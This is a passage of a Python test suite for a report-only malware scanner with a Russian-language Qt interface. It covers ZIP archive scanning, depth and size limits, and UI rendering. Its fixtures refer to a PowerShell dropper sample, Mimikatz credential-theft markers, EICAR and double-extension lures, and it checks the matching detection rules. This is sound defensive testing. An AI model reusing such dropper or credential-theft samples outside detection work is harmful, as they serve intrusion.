        if created.returncode != 0 or not link.exists():
            self.skipTest("junction creation is not available")

        def remove_link():
            try:
                os.rmdir(link)
            except OSError:
                subprocess.run(["cmd", "/c", "rmdir", str(link)], capture_output=True)

        self.addCleanup(remove_link)
        res = scanner.scan("quick", zip_enabled=False, roots=[str(root)])
        self.assertGreaterEqual(res["dirs_skipped_reparse"], 1)
        self.assertEqual(res["files_seen"], 1)
        self.assertEqual(res["threats_total"], 1)
        self.assertEqual(res["threats"][0]["location"], str(root / "target" / "tool.ps1"))
        self.assertFalse(res["cancelled"])
        self.assertLess(res["duration"], 10.0)


# ---------------------------------------------------------------------------
# ZIP archives (in memory + on disk)
# ---------------------------------------------------------------------------

class ZipScanTests(ScannerTestBase):
    def _bundle(self) -> bytes:
        return _zip_bytes({
            "docs/report.pdf.exe": b"MZ" + b"\x00" * 20,
            "bin/dropper.ps1": SCRIPT_DROPPER,
            "bin/svchost.exe": b"benign",
            "creds.txt": MIMIKATZ_MARKER,
            "notes.txt": b"just notes",
        })

    def test_memory_zip_full_mode_scans_every_entry(self):
        blob = self._bundle()
        res = scanner.scan_zip_bytes(blob, "memory.zip", mode="full")
        self.assertEqual(res["archives_scanned"], 1)
        self.assertEqual(res["archives_with_errors"], 0)
        self.assertEqual(res["archive_entries_scanned"], 5)
        self.assertEqual(res["archive_entries_filtered"], 0)
        self.assertEqual(res["archive_entries_skipped"], 0)
        self.assertEqual(res["errors"], 0)
        self.assertEqual(res["threats_total"], 4)
        self.assertEqual(res["threats_high"], 1)
        self.assertEqual(res["threats_medium"], 3)
        expected_bytes = (22 + len(SCRIPT_DROPPER) + 6 + len(MIMIKATZ_MARKER) + 10)
        self.assertEqual(res["bytes_scanned"], expected_bytes)

        by_entry = {t["entry"]: t for t in res["threats"]}
        self.assertEqual(set(by_entry), {"docs/report.pdf.exe", "bin/dropper.ps1", "bin/svchost.exe", "creds.txt"})
        report = by_entry["docs/report.pdf.exe"]
        self.assertEqual(report["location"], "memory.zip → docs/report.pdf.exe")
        self.assertEqual(report["container"], "memory.zip")
        self.assertEqual(report["path"], "memory.zip")
        self.assertEqual(report["sha256"], _sha(b"MZ" + b"\x00" * 20))
        self.assertEqual(report["size"], 22)
        self.assertEqual(report["rules"], ["heur:double_extension"])
        dropper = by_entry["bin/dropper.ps1"]
        self.assertEqual(set(dropper["rules"]), {"heur:script:encoded_powershell", "heur:script:hidden_bypass"})
        self.assertEqual(by_entry["bin/svchost.exe"]["rules"], ["heur:system_masquerade"])
        creds = by_entry["creds.txt"]
        self.assertEqual(creds["severity"], "high")
        self.assertEqual(creds["rules"], ["mimikatz_markers"])
        # High severity first.
        self.assertEqual(res["threats"][0]["entry"], "creds.txt")

    def test_memory_zip_quick_mode_filters_entry_extensions(self):
        blob = self._bundle()
        res = scanner.scan_zip_bytes(blob, "memory.zip", mode="quick")
        self.assertEqual(res["archive_entries_scanned"], 3)
        self.assertEqual(res["archive_entries_filtered"], 2)
        self.assertEqual(res["archive_entries_skipped"], 0)
        self.assertEqual(res["threats_total"], 3)
        self.assertEqual({t["entry"] for t in res["threats"]}, {
            "docs/report.pdf.exe", "bin/dropper.ps1", "bin/svchost.exe",
        })
        self.assertEqual(res["archives_scanned"], 1)

    def test_memory_zip_eicar_is_detected_in_quick_and_full(self):
        blob = _zip_bytes({"eicar.com": signatures.EICAR_TEST_STRING, "ok.txt": b"hello"})
        for mode in ("full", "quick"):
            with self.subTest(mode=mode):
                res = scanner.scan_zip_bytes(blob, "mem.zip", mode=mode)
                self.assertEqual(res["threats_total"], 1)
                threat = res["threats"][0]
                self.assertEqual(threat["severity"], "high")
                self.assertIn("EICAR", threat["name"])
                self.assertEqual(set(threat["rules"]), {"eicar", "eicar_sha256"})
                self.assertEqual(threat["sha256"], signatures.EICAR_SHA256)
                self.assertEqual(threat["entry"], "eicar.com")
                self.assertEqual(threat["location"], "mem.zip → eicar.com")
        # Nested in-memory archive with EICAR.
        outer = _zip_bytes({"inner.zip": _zip_bytes({"e/eicar.com": signatures.EICAR_TEST_STRING})})
        res = scanner.scan_zip_bytes(outer, "outer.zip", mode="quick")
        self.assertEqual(res["archives_scanned"], 2)
        self.assertEqual(res["threats_total"], 1)
        self.assertEqual(res["threats"][0]["entry"], "inner.zip → e/eicar.com")
        self.assertEqual(res["threats"][0]["location"], "outer.zip → inner.zip → e/eicar.com")
        self.assertEqual(res["threats"][0]["sha256"], signatures.EICAR_SHA256)

    def test_nested_zip_and_depth_limit(self):
        l3 = _zip_bytes({"deep.pdf.exe": b"x"})
        l2 = _zip_bytes({"l3.zip": l3, "visible.pdf.exe": b"y"})
        l1 = _zip_bytes({"l2.zip": l2})
        outer = _zip_bytes({"l1.zip": l1})
        res = scanner.scan_zip_bytes(outer, "top.zip", mode="full")
        self.assertEqual(res["archives_scanned"], 3)  # top.zip, l1.zip, l2.zip
        self.assertEqual(res["archive_entries_skipped"], 1)  # l3.zip is too deep
        self.assertEqual(res["archive_entries_scanned"], 1)
        self.assertEqual(res["threats_total"], 1)
        threat = res["threats"][0]
        self.assertEqual(threat["entry"], "l1.zip → l2.zip → visible.pdf.exe")
        self.assertEqual(threat["location"], "top.zip → l1.zip → l2.zip → visible.pdf.exe")
        self.assertEqual(threat["container"], "top.zip")
        # Depth limit patched to 0: even the first nested archive is skipped.
        with mock.patch.object(scanner, "MAX_ZIP_DEPTH", 0):
            flat = scanner.scan_zip_bytes(outer, "top.zip", mode="full")
        self.assertEqual(flat["archives_scanned"], 1)
        self.assertEqual(flat["archive_entries_skipped"], 1)
        self.assertEqual(flat["threats_total"], 0)

    def test_encrypted_entry_is_skipped(self):
        blob = _zip_bytes({"secret.pdf.exe": b"aaaa", "open.pdf.exe": b"bbbb"},
                          compression=zipfile.ZIP_STORED)
        blob = _mark_encrypted(blob, "secret.pdf.exe")
        with zipfile.ZipFile(io.BytesIO(blob)) as zf:
            self.assertTrue(zf.getinfo("secret.pdf.exe").flag_bits & 0x1)
            self.assertFalse(zf.getinfo("open.pdf.exe").flag_bits & 0x1)
        res = scanner.scan_zip_bytes(blob, "enc.zip", mode="full")
        self.assertEqual(res["archive_entries_skipped"], 1)
        self.assertEqual(res["archive_entries_scanned"], 1)
        self.assertEqual(res["errors"], 0)
        self.assertEqual(res["archives_with_errors"], 0)
        self.assertEqual([t["entry"] for t in res["threats"]], ["open.pdf.exe"])

    def test_zip_entry_size_limit(self):
        blob = _zip_bytes({"big.pdf.exe": b"\x00" * 100, "small.pdf.exe": b"ok"})
        with mock.patch.object(scanner, "MAX_ZIP_ENTRY_BYTES", 32):
            res = scanner.scan_zip_bytes(blob, "lim.zip", mode="full")
        self.assertEqual(res["archive_entries_scanned"], 1)
        self.assertEqual(res["archive_entries_skipped"], 1)
        self.assertEqual([t["entry"] for t in res["threats"]], ["small.pdf.exe"])

    def test_zip_total_bytes_budget(self):
        blob = _zip_bytes({"a.pdf.exe": b"a" * 20, "b.pdf.exe": b"b" * 20},
                          compression=zipfile.ZIP_STORED)
        with mock.patch.object(scanner, "MAX_ZIP_TOTAL_BYTES", 25):
            res = scanner.scan_zip_bytes(blob, "lim.zip", mode="full")
        self.assertEqual(res["archive_entries_scanned"], 1)
        self.assertEqual(res["archive_entries_skipped"], 1)
        self.assertEqual(res["bytes_scanned"], 20)
        self.assertEqual([t["entry"] for t in res["threats"]], ["a.pdf.exe"])

    def test_zip_entry_count_limit(self):
        blob = _zip_bytes({f"f{i}.pdf.exe": b"x" for i in range(5)})
        with mock.patch.object(scanner, "MAX_ZIP_ENTRIES", 2):
            res = scanner.scan_zip_bytes(blob, "lim.zip", mode="full")
        self.assertEqual(res["archive_entries_scanned"], 2)
        self.assertEqual(res["archive_entries_skipped"], 3)
        self.assertEqual([t["entry"] for t in res["threats"]], ["f0.pdf.exe", "f1.pdf.exe"])

    def test_corrupt_nested_and_disk_archives_are_counted_not_fatal(self):
        blob = _zip_bytes({"broken.zip": b"not a zip at all", "good.pdf.exe": b"x"})
        res = scanner.scan_zip_bytes(blob, "mixed.zip", mode="full")
        self.assertEqual(res["archives_scanned"], 1)  # only the outer archive opened
        self.assertEqual(res["archives_with_errors"], 1)
        self.assertEqual(res["errors"], 1)
        self.assertEqual([t["entry"] for t in res["threats"]], ["good.pdf.exe"])

        self._write("bad.zip", b"PK\x03\x04garbage")
        on_disk = scanner.scan("quick", zip_enabled=True, roots=[str(self.scan_dir)])
        self.assertEqual(on_disk["archives_scanned"], 0)
        self.assertEqual(on_disk["archives_with_errors"], 1)
        self.assertEqual(on_disk["errors"], 1)
        self.assertEqual(on_disk["threats_total"], 0)
        self.assertFalse(on_disk["cancelled"])

    def test_disk_zip_quick_off_on_and_full(self):
        root = self.scan_dir
        zip_path = self._write("pack.zip", _zip_bytes({
            "bin/dropper.ps1": SCRIPT_DROPPER,
            "docs/report.pdf.exe": b"x",
            "notes.txt": b"hello",
        }))
        self._write("readme.md", b"hello")

        quick_off = scanner.scan("quick", zip_enabled=False, roots=[str(root)])
        self.assertEqual(quick_off["files_seen"], 2)
        self.assertEqual(quick_off["files_scanned"], 0)
        self.assertEqual(quick_off["files_skipped_filter"], 2)
        self.assertEqual(quick_off["archives_scanned"], 0)
        self.assertEqual(quick_off["threats_total"], 0)

        quick_on = scanner.scan("quick", zip_enabled=True, roots=[str(root)])
        self.assertEqual(quick_on["files_seen"], 2)
        self.assertEqual(quick_on["files_scanned"], 0)
        self.assertEqual(quick_on["files_skipped_filter"], 1)  # readme.md only
        self.assertEqual(quick_on["archives_scanned"], 1)
        self.assertEqual(quick_on["archive_entries_scanned"], 2)
        self.assertEqual(quick_on["archive_entries_filtered"], 1)  # notes.txt
        self.assertEqual(quick_on["threats_total"], 2)
        by_entry = {t["entry"]: t for t in quick_on["threats"]}
        self.assertEqual(set(by_entry), {"bin/dropper.ps1", "docs/report.pdf.exe"})
        dropper = by_entry["bin/dropper.ps1"]
        self.assertEqual(dropper["container"], str(zip_path))
        self.assertEqual(dropper["path"], str(zip_path))
        self.assertEqual(dropper["location"], f"{zip_path} → bin/dropper.ps1")
        self.assertEqual(set(dropper["rules"]), {"heur:script:encoded_powershell", "heur:script:hidden_bypass"})

        full_off = scanner.scan("full", zip_enabled=False, roots=[str(root)])
        self.assertEqual(full_off["files_scanned"], 2)
        self.assertEqual(full_off["archives_scanned"], 0)
        self.assertEqual(full_off["threats_total"], 0)

        full_on = scanner.scan("full", zip_enabled=True, roots=[str(root)])
        self.assertEqual(full_on["files_scanned"], 2)
        self.assertEqual(full_on["archives_scanned"], 1)
        self.assertEqual(full_on["archive_entries_scanned"], 3)
        self.assertEqual(full_on["archive_entries_filtered"], 0)
        self.assertEqual(full_on["threats_total"], 2)


# ---------------------------------------------------------------------------
# Config key scan_zip
# ---------------------------------------------------------------------------

class ScanConfigTests(ScannerTestBase):
    def test_scan_zip_default_is_true(self):
        self.assertIn("scan_zip", config.DEFAULTS)
        self.assertIs(config.DEFAULTS["scan_zip"], True)
        self.assertIs(config.load_config()["scan_zip"], True)

    def test_scan_zip_roundtrip_and_validation(self):
        config.save_config(dict(config.DEFAULTS, scan_zip=False))
        self.assertIs(config.load_config()["scan_zip"], False)
        config.save_config(dict(config.DEFAULTS, scan_zip=True))
        self.assertIs(config.load_config()["scan_zip"], True)
        for bad in ("no", 0, 1, None, [], {}, "false"):
            with self.subTest(bad=bad):
                config.save_config(dict(config.DEFAULTS, scan_zip=bad))
                self.assertIs(config.load_config()["scan_zip"], True)

    def test_missing_scan_zip_key_defaults_to_true(self):
        raw = {k: v for k, v in config.DEFAULTS.items() if k != "scan_zip"}
        paths.config_path().write_text(json.dumps(raw), encoding="utf-8")
        loaded = config.load_config()
        self.assertIs(loaded["scan_zip"], True)
        self.assertEqual(set(loaded), set(config.DEFAULTS))


# ---------------------------------------------------------------------------
# Scanner page (UI, offscreen)
# ---------------------------------------------------------------------------

class FakeMain:
    def __init__(self, cfg: dict):
        self.config = cfg
        self.toasts: list[tuple[str, str]] = []

    def notify(self, text: str, tone: str = "ok"):
        self.toasts.append((text, tone))


class ScannerUiTests(ScannerTestBase):
    def _make_page(self, cfg: dict | None = None) -> tuple[FakeMain, ScannerPage]:
        main = FakeMain(dict(config.DEFAULTS) if cfg is None else dict(cfg))
        page = ScannerPage(main)
        self.addCleanup(page.shutdown)
        return main, page

    def _wait_until(self, predicate, timeout: float = 8.0, message: str = "Условие не выполнено вовремя"):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            QApplication.processEvents()
            if predicate():
                return
            time.sleep(0.01)
        QApplication.processEvents()
        if not predicate():
            self.fail(message)

    def _wait_idle(self, page: ScannerPage, timeout: float = 10.0):
        self._wait_until(
            lambda: not page._loading and not any(w.isRunning() for w in list(getattr(page, "_tx_workers", []))),
            timeout=timeout, message="Сканирование не завершилось за отведённое время",
        )
        QApplication.processEvents()

    def _fake_slow_scan(self, block_at: int | None = 3, limit: int | None = None):
        """Deterministic stand-in for scanner.scan: emits progress, then waits for cancel (or block release)."""
        gate = threading.Event()

        def fake_scan(mode="quick", zip_enabled=True, roots=None, progress=None, on_threat=None, cancel=None, **_kw):
            n = 0
            while not cancel.is_set():
                n += 1
                if limit is not None and n > limit:
                    break
                if progress is not None:
                    progress({
                        "phase": "scan", "mode": mode, "zip_enabled": zip_enabled,
                        "current": rf"C:\Temp\file{n}.exe", "dirs_scanned": 1, "files_seen": n,
                        "files_scanned": n, "archive_entries_scanned": 0, "archives_scanned": 0,
                        "threats_high": 0, "threats_medium": 0, "threats_total": 0,
                        "bytes_scanned": n * 10, "errors": 0, "elapsed": n * 0.1,
                    })
                if block_at is not None and n == block_at:
                    deadline = time.monotonic() + 6.0
                    while not gate.is_set() and not cancel.is_set() and time.monotonic() < deadline:
                        time.sleep(0.005)
                    break
                time.sleep(0.002)
            cancelled = cancel.is_set()
            return {
                "mode": mode, "roots": list(roots or []), "zip_enabled": zip_enabled,
                "dirs_scanned": 1, "dirs_skipped_reparse": 0, "files_seen": n, "files_scanned": n,
                "files_skipped_filter": 0, "files_skipped_size": 0, "files_skipped_reparse": 0,
                "errors": 0, "bytes_scanned": n * 10, "archives_scanned": 0, "archives_with_errors": 0,
                "archive_entries_scanned": 0, "archive_entries_filtered": 0, "archive_entries_skipped": 0,
                "threats_high": 0, "threats_medium": 0, "threats_total": 0,
                "duration": round(n * 0.002, 3), "cancelled": cancelled, "threats": [],
            }

        return fake_scan, gate

    # --- static layout / navigation --------------------------------------
    def test_navigation_registration(self):
        from totalityx.ui.main_window import NAV, PAGES

        self.assertIn("scanner", PAGES)
        title, icon, cls = PAGES["scanner"]
        self.assertEqual(title, "Сканер")
        self.assertTrue(icon)
        self.assertIs(cls, ScannerPage)
        ids = [value for kind, value in NAV if kind == "page"]
        self.assertEqual(ids[:3], ["dashboard", "checkup", "scanner"])
        sections = [value for kind, value in NAV if kind == "section"]
        self.assertEqual(sections[0], "ГЛАВНОЕ")
        nav_pairs = list(NAV)
        self.assertEqual(nav_pairs.index(("page", "scanner")), nav_pairs.index(("page", "checkup")) + 1)
        self.assertLess(nav_pairs.index(("page", "scanner")), nav_pairs.index(("section", "СИСТЕМА")))
        self.assertIn("filecheck", PAGES)
        self.assertEqual(nav_pairs.index(("page", "filecheck")), nav_pairs.index(("page", "scanner")) + 1)
        self.assertLess(nav_pairs.index(("page", "filecheck")), nav_pairs.index(("section", "СИСТЕМА")))
        self.assertEqual(len(ids), 15)

    def test_initial_state_and_buttons(self):
        main, page = self._make_page()
        self.assertEqual(page.title, "Сканер")
        self.assertEqual(page.quick_btn.text(), "Быстрое сканирование")
        self.assertEqual(page.full_btn.text(), "Полное сканирование")
        self.assertEqual(page.stop_btn.text(), "Остановить")
        self.assertTrue(page.quick_btn.isEnabled())
        self.assertTrue(page.full_btn.isEnabled())
        self.assertFalse(page.stop_btn.isEnabled())
        self.assertTrue(page.zip_chk.isChecked())
        self.assertIn("ZIP", page.zip_chk.text())
        self.assertEqual(page.banner.objectName(), "infoBanner")
        self.assertIn("только отчёт", page.banner.text())
        self.assertIn("Быстрое сканирование", page.banner.text())
        self.assertEqual(page.mode_label.objectName(), "dim")
        self.assertIn("системный диск", page.mode_label.text())
        self.assertIn("без распаковки", page.mode_label.text())
        self.assertIn(signatures.DB_VERSION, page.db_label.text())
        self.assertIn("не заменяет", page.db_label.text())
        headers = [page.table.horizontalHeaderItem(i).text() for i in range(page.table.columnCount())]
        self.assertEqual(headers, ["Уровень", "Обнаружение", "Расположение", "Причина"])
        self.assertEqual(page.table.rowCount(), 0)
        for card in (page.c_files, page.c_threats, page.c_suspicious, page.c_archives):
            self.assertEqual(card.value.text(), "—")
        self.assertEqual(page.c_threats.label.text(), "Угрозы")
        self.assertEqual(page.c_suspicious.label.text(), "Подозрения")
        self.assertEqual(page.c_files.label.text(), "Проверено файлов")
        self.assertEqual(page.c_archives.label.text(), "Архивы")
        self.assertTrue(page.progress.isHidden())
        self.assertTrue(page.status_label.isHidden())
        self.assertTrue(page.scope_label.isHidden())
        self.assertTrue(page.detail_label.isHidden())
        self.assertFalse(page.has_run)
        self.assertEqual(main.toasts, [])
        # Opening the page must never start a scan by itself.
        page.on_show()
        QApplication.processEvents()
        self.assertTrue(page._loaded)
        self.assertFalse(page._loading)
        self.assertEqual(getattr(page, "_tx_workers", []), [])
        self.assertFalse(page.has_run)

    def test_buttons_call_start_scan_with_proper_mode(self):
        _main, page = self._make_page()
        with mock.patch.object(page, "start_scan") as start:
            page.quick_btn.click()
            page.full_btn.click()
        self.assertEqual([c.args for c in start.call_args_list], [("quick",), ("full",)])

    def test_zip_checkbox_persists_to_config(self):
        _main, page = self._make_page()
        page.zip_chk.setChecked(False)
        self.assertIs(page.main.config["scan_zip"], False)
        self.assertIs(config.load_config()["scan_zip"], False)
        self.assertTrue(paths.config_path().exists())
        # A new page created from the saved config remembers the choice.
        _main2, page2 = self._make_page(config.load_config())
        self.assertFalse(page2.zip_chk.isChecked())
        page.zip_chk.setChecked(True)
        self.assertIs(config.load_config()["scan_zip"], True)

    def test_invalid_mode_is_rejected(self):
        _main, page = self._make_page()
        with self.assertRaises(ValueError):
            page.start_scan("turbo")
        self.assertFalse(page._loading)
        self.assertTrue(page.quick_btn.isEnabled())
        self.assertTrue(page.full_btn.isEnabled())
        self.assertFalse(page.stop_btn.isEnabled())
        self.assertIn("только отчёт", page.banner.text())

    # --- live updates -----------------------------------------------------
    def test_live_progress_and_threat_rendering(self):
        _main, page = self._make_page()
        page._loading = True
        page._mode = "quick"
        self.addCleanup(lambda: setattr(page, "_loading", False))
        page._on_progress({
            "phase": "scan", "mode": "quick", "zip_enabled": True,
            "current": r"C:\Windows\System32\drivers\etc\hosts.exe",
            "files_scanned": 5, "archive_entries_scanned": 2, "archives_scanned": 1,
            "threats_high": 1, "threats_medium": 2, "elapsed": 4.2,
        })
        self.assertEqual(page.c_files.value.text(), "7")
        self.assertEqual(page.c_threats.value.text(), "1")
        self.assertEqual(page.c_suspicious.value.text(), "2")
        self.assertEqual(page.c_archives.value.text(), "1")
        self.assertEqual(page.c_files.hint.text(), "Из них в ZIP-архивах: 2")
        self.assertIn("color: #f87171", page.c_threats.value.styleSheet())
        self.assertIn("color: #fbbf24", page.c_suspicious.value.styleSheet())
        self.assertEqual(page.status_label.text(), r"Текущий файл: C:\Windows\System32\drivers\etc\hosts.exe")
        self.assertFalse(page.status_label.isHidden())
        self.assertTrue(page.banner.text().startswith("Выполняется быстрое сканирование… 4 с"))
        self.assertIn("проверено файлов: 7", page.banner.text())
        self.assertIn("угроз: 1", page.banner.text())
        self.assertIn("подозрений: 2", page.banner.text())
        # Long paths are middle-elided in the status line.
        long_path = "C:\\" + "very_long_directory_name\\" * 12 + "file.exe"
        page._on_progress({
            "phase": "scan", "mode": "quick", "zip_enabled": True, "current": long_path,
            "files_scanned": 5, "archive_entries_scanned": 2, "archives_scanned": 1,
            "threats_high": 1, "threats_medium": 2, "elapsed": 5.0,
        })
        self.assertIn("…", page.status_label.text())
        self.assertLess(len(page.status_label.text()), 180)
        self.assertTrue(page.status_label.text().endswith("file.exe"))

        # Threats arrive through the Qt signal and are appended live.
        t_med = _threat()
        page.threat_found.emit(t_med)
        self.assertEqual(page.table.rowCount(), 1)
        self.assertEqual(page.table.item(0, 0).text(), "Подозрение")
        self.assertEqual(page.table.item(0, 1).text(), "Двойное расширение")
        self.assertEqual(page.table.item(0, 2).text(), t_med["location"])
        self.assertEqual(page.table.item(0, 3).text(), t_med["reason"])
        self.assertEqual(page.table.item(0, 0).data(scanner_page_module.Qt.UserRole), t_med)
        self.assertIn("SHA-256: " + t_med["sha256"], page.table.item(0, 2).toolTip())

        archive_threat = _threat(
            name="Первое обнаружение", names=["Первое обнаружение", "Второе обнаружение"],
            severity="high", severity_ru="Угроза", container=r"C:\Temp\pack.zip",
            entry="inner/dropper.ps1", location=r"C:\Temp\pack.zip → inner/dropper.ps1",
            rules=["rule_one", "rule_two"], reason="Причина обнаружения.",
        )
        page.threat_found.emit(archive_threat)
        self.assertEqual(page.table.rowCount(), 2)
        self.assertEqual(page.table.item(1, 0).text(), "Угроза")
        self.assertEqual(page.table.item(1, 0).foreground().color().name(), "#f87171")
        self.assertEqual(page.table.item(1, 1).toolTip(), "Первое обнаружение\nВторое обнаружение")
        self.assertIn("Обнаружения: Первое обнаружение; Второе обнаружение", page.table.item(1, 2).toolTip())
        self.assertIn("SHA-256: " + archive_threat["sha256"], page.table.item(1, 2).toolTip())

        # Selecting rows fills the detail line.
        self.assertTrue(page.detail_label.isHidden())
        page.table.selectRow(0)
        QApplication.processEvents()
        self.assertFalse(page.detail_label.isHidden())
        self.assertIn("Путь: " + t_med["path"], page.detail_label.text())
        self.assertIn("SHA-256: " + t_med["sha256"], page.detail_label.text())
        self.assertIn("Правила: heur:double_extension", page.detail_label.text())
        page.table.selectRow(1)
        QApplication.processEvents()
        detail = page.detail_label.text()
        self.assertIn("Архив: " + archive_threat["container"], detail)
        self.assertIn("Запись: inner/dropper.ps1", detail)
        self.assertIn("Правила: rule_one, rule_two", detail)
        self.assertIn("Обнаружения: Первое обнаружение; Второе обнаружение", detail)

        # Updates are ignored once the scan is no longer running.
        page._loading = False
        page.threat_found.emit(_threat(location="ignored.exe"))
        page._on_progress({"mode": "quick", "current": "ignored.exe", "files_scanned": 999})
        self.assertEqual(page.table.rowCount(), 2)
        self.assertEqual(page.c_files.value.text(), "7")

    # --- real scans through the page --------------------------------------
    def test_real_quick_scan_fills_report_and_keeps_files(self):
        root = self.scan_dir
        report = self._write("report.pdf.exe", b"MZ" + b"\x00" * 16)
        dropper = self._write("dropper.ps1", SCRIPT_DROPPER)
        self._write("readme.md", b"hello")
        before = {p.relative_to(root).as_posix(): p.read_bytes() for p in root.rglob("*") if p.is_file()}
        main, page = self._make_page()

        page.start_scan("quick", roots=[str(root)])
        # Running state is applied synchronously before the worker finishes.
        self.assertTrue(page._loading)
        self.assertFalse(page.quick_btn.isEnabled())
        self.assertFalse(page.full_btn.isEnabled())
        self.assertTrue(page.stop_btn.isEnabled())
        self.assertFalse(page.zip_chk.isEnabled())
        self.assertFalse(page.progress.isHidden())
        self.assertEqual((page.progress.minimum(), page.progress.maximum()), (0, 0))
        self.assertTrue(page.banner.text().startswith("Выполняется быстрое сканирование…"))
        self.assertTrue(page.scope_label.isHidden())

        self._wait_idle(page)
        self.assertTrue(page.has_run)
        res = page.last_result
        self.assertEqual(res["mode"], "quick")
        self.assertFalse(res["cancelled"])
        self.assertEqual(res["files_scanned"], 2)
        self.assertEqual(res["files_skipped_filter"], 1)
        self.assertEqual(res["threats_total"], 2)

        # Table report.
        self.assertEqual(page.table.rowCount(), 2)
        rows = {}
        for r in range(2):
            rows[page.table.item(r, 1).text()] = (
                page.table.item(r, 0).text(), page.table.item(r, 2).text(), page.table.item(r, 3).text(),
            )
        self.assertEqual(set(rows), {"Двойное расширение", "Запуск закодированной команды PowerShell"})
        level, loc, reason = rows["Двойное расширение"]
        self.assertEqual(level, "Подозрение")
        self.assertEqual(loc, str(report))
        self.assertIn("два расширения", reason)
        level, loc, reason = rows["Запуск закодированной команды PowerShell"]
        self.assertEqual(level, "Подозрение")
        self.assertEqual(loc, str(dropper))
        self.assertIn("PowerShell", reason)
        self.assertTrue(page.detail_label.isHidden())

        # Selecting a row shows full details.
        page.table.selectRow(0)
        QApplication.processEvents()
        self.assertFalse(page.detail_label.isHidden())
        selected_loc = page.table.item(0, 2).text()
        self.assertIn("Путь: " + selected_loc, page.detail_label.text())
        self.assertIn("SHA-256: " + _sha(Path(selected_loc).read_bytes()), page.detail_label.text())

        # Stat cards.
        self.assertEqual(page.c_files.value.text(), "2")
        self.assertEqual(page.c_files.hint.text(), "Файлов на дисках: 2 · в ZIP-архивах: 0")
        self.assertEqual(page.c_threats.value.text(), "0")
        self.assertEqual(page.c_threats.pill.text(), "не найдено")
        self.assertEqual(page.c_suspicious.value.text(), "2")
        self.assertEqual(page.c_suspicious.pill.text(), "есть")
        self.assertFalse(page.c_suspicious.pill.isHidden())
        self.assertEqual(page.c_archives.value.text(), "0")
        self.assertEqual(page.c_archives.hint.text(), "ZIP-архивы без распаковки · ошибок: 0")
        self.assertTrue(page.c_archives.pill.isHidden())
        self.assertIn("color: #fbbf24", page.c_suspicious.value.styleSheet())

        # Banners / scope / footer state.
        self.assertEqual(page.banner.objectName(), "warningBanner")
        self.assertIn("Обнаружено угроз: 0, подозрений: 2", page.banner.text())
        self.assertIn("не изменялись и не удалялись", page.banner.text())
        self.assertFalse(page.scope_label.isHidden())
        scope = page.scope_label.text()
        self.assertIn("Итог:", scope)
        self.assertIn("файлов на дисках — 2, записей в ZIP-архивах — 0, архивов — 0", scope)
        self.assertIn("пропущено по фильтру быстрого режима — 1", scope)
        self.assertIn("Длительность:", scope)
        self.assertIn(f"Область: {os.path.abspath(root)}.", scope)
        self.assertNotIn("остановлено", scope)
        self.assertEqual(main.toasts[-1], ("Сканирование завершено: найдено 2 (0 угроз, 2 подозрений)", "warn"))

        # Controls restored.
        self.assertTrue(page.quick_btn.isEnabled())
        self.assertTrue(page.full_btn.isEnabled())
        self.assertFalse(page.stop_btn.isEnabled())
        self.assertEqual(page.stop_btn.text(), "Остановить")
        self.assertTrue(page.zip_chk.isEnabled())
        self.assertTrue(page.progress.isHidden())
        self.assertTrue(page.status_label.isHidden())
        self.assertIsNone(page._cancel)
        self.assertFalse(page._stopping)
        self.assertEqual(list(getattr(page, "_tx_workers", [])), [])

        # Report-only: no file was created, deleted or modified.
        after = {p.relative_to(root).as_posix(): p.read_bytes() for p in root.rglob("*") if p.is_file()}
        self.assertEqual(before, after)

        # The scan is recorded in the action journal.
        entry = logger.read_actions(limit=1)[0]
        self.assertEqual(entry["action"], "Сканирование файлов")
        self.assertIn("режим: быстрое", entry["details"])
        self.assertIn("угроз: 0, подозрений: 2", entry["details"])

    def test_clean_scan_and_full_mode(self):
        root = self.scan_dir
        self._write("readme.md", b"hello")
        self._write("photo.jpg", b"\xff\xd8\xff\xe0" + b"jpeg")
        main, page = self._make_page()

        page.start_scan("quick", roots=[str(root)])
        self._wait_idle(page)
        self.assertEqual(page.table.rowCount(), 0)
        self.assertEqual(page.banner.objectName(), "infoBanner")
        self.assertTrue(page.banner.text().startswith("Угроз и подозрений не найдено."))
        self.assertIn("Сканер не заменяет", page.banner.text())
        self.assertEqual(page.c_files.value.text(), "0")
        self.assertEqual(page.c_threats.value.text(), "0")
        self.assertEqual(page.c_threats.pill.text(), "не найдено")
        self.assertEqual(page.c_suspicious.pill.text(), "нет")
        self.assertIn("пропущено по фильтру быстрого режима — 2", page.scope_label.text())
        self.assertEqual(main.toasts[-1], ("Сканирование завершено: ничего не найдено", "ok"))
        self.assertTrue(page.detail_label.isHidden())

        # Full mode scans every file (both are clean).
        page.start_scan("full", roots=[str(root)])
        self._wait_idle(page)
        self.assertEqual(page.last_result["mode"], "full")
        self.assertEqual(page.last_result["files_scanned"], 2)
        self.assertEqual(page.c_files.value.text(), "2")
        self.assertEqual(page.c_files.hint.text(), "Файлов на дисках: 2 · в ZIP-архивах: 0")
        self.assertNotIn("пропущено по фильтру", page.scope_label.text())
        self.assertIn("файлов на дисках — 2", page.scope_label.text())
        self.assertEqual(page.table.rowCount(), 0)

    def test_zip_archive_via_page_off_and_on(self):
        root = self.scan_dir
        zip_path = self._write("pack.zip", _zip_bytes({
            "bin/dropper.ps1": SCRIPT_DROPPER,
            "docs/report.pdf.exe": b"x",
            "notes.txt": b"hello",
        }))
        self._write("readme.md", b"hello")
        main, page = self._make_page()

        page.zip_chk.setChecked(False)
        page.start_scan("quick", roots=[str(root)])
        self._wait_idle(page)
        self.assertEqual(page.table.rowCount(), 0)
        self.assertEqual(page.c_archives.value.text(), "0")
        self.assertEqual(page.c_archives.hint.text(), "Проверка ZIP-архивов была отключена")
        self.assertIn("ZIP-архивы не проверялись", page.scope_label.text())
        self.assertIn("ZIP-архивы не проверялись", page.banner.text())
        self.assertEqual(main.toasts[-1][0], "Сканирование завершено: ничего не найдено")

        page.zip_chk.setChecked(True)
        page.start_scan("quick", roots=[str(root)])
        self._wait_idle(page)
        self.assertEqual(page.table.rowCount(), 2)
        by_loc = {page.table.item(r, 2).text(): r for r in range(2)}
        self.assertEqual(set(by_loc), {f"{zip_path} → bin/dropper.ps1", f"{zip_path} → docs/report.pdf.exe"})
        self.assertEqual(page.table.item(by_loc[f"{zip_path} → bin/dropper.ps1"], 1).text(),
                         "Запуск закодированной команды PowerShell")
        self.assertEqual(page.table.item(by_loc[f"{zip_path} → docs/report.pdf.exe"], 1).text(),
                         "Двойное расширение")
        self.assertEqual(page.c_files.value.text(), "2")
